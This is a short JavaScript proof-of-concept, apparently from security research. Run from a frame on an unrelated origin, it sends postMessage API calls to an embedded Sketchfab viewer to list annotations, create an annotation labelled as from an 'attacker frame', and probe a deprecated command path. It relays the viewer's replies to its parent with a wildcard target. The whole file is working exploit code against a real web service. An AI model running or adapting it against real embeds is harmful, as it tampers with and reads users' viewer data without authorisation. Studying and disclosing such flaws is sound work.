(function(){
  var q = new URLSearchParams(location.search);
  var t = parseInt(q.get('t'), 10);
  var mode = q.get('mode') || 'versioned';
  var iid = q.get('iid') || 'vuln1';
  var nonce = q.get('n') || Math.random().toString(36).slice(2);
  function log(o){ try{ parent.postMessage({relay:true, from:nonce, t:t, mode:mode, data:o}, '*'); }catch(e){} }
  window.addEventListener('message', function(e){
    if (e.origin !== 'https://sketchfab.com') return;
    var d = e.data;
    var summary;
    try { summary = JSON.parse(JSON.stringify(d)); } catch(err) { summary = String(d); }
    if (summary && summary.results && summary.results.length) {
      summary = {type:summary.type, instanceId:summary.instanceId, requestId:summary.requestId,
                 r0:summary.results[0], r1:summary.results[1],
                 r2: Array.isArray(summary.results[2]) ? summary.results[2].length : summary.results[2],
                 r2sample: Array.isArray(summary.results[2]) ? summary.results[2].slice(0,8) : undefined,
                 json:(JSON.stringify(summary.results)||'').slice(0,400)};
    }
    log({event:'child-got', origin:e.origin, data:summary});
  });
  log({event:'child-start', href:location.href, origin:String(window.origin), targetIndex:t, mode:mode, iid:iid});
  var n = 0;
  var iv = setInterval(function(){
    n++;
    if (n > 30) { clearInterval(iv); log({event:'child-done'}); return; }
    try {
      var target = parent.frames[t];
      if (!target) { log({event:'no-target', n:n}); return; }
      if (mode === 'versioned') {
        if (n === 1 || n % 6 === 0) {
          target.postMessage({type:'api.initialize', requestId:'init'+n, name:'1.12.1', instanceId:iid}, 'https://sketchfab.com');
        }
        if (n === 2 || n % 6 === 0) {
          target.postMessage({type:'api.request', instanceId:iid, requestId:'ann'+n, member:'getAnnotationList', arguments:[]}, 'https://sketchfab.com');
        }
        if (n === 4) {
          target.postMessage({type:'api.request', instanceId:iid, requestId:'create'+n, member:'createAnnotationFromScenePosition', arguments:[[0,0,0],[0,-5,2],[0,0,0],'attacker-frame-annotation-'+nonce,'created from an unrelated origin']}, 'https://sketchfab.com');
        }
        if (n === 5) {
          target.postMessage({type:'api.request', instanceId:iid, requestId:'list2'+n, member:'getAnnotationList', arguments:[]}, 'https://sketchfab.com');
        }
      } else {
        if (n === 1 || n % 6 === 0) {
          target.postMessage({command:'lookat', eye:[0,8,8], target:[0,0,0], duration:0.1}, 'https://sketchfab.com');
          target.postMessage({command:'answer', status:'probe', nonce:nonce, note:'deprecated-api-any-origin'}, 'https://sketchfab.com');
        }
      }
    } catch(e) { log({event:'err', err:String(e), n:n}); }
  }, 400);
})();
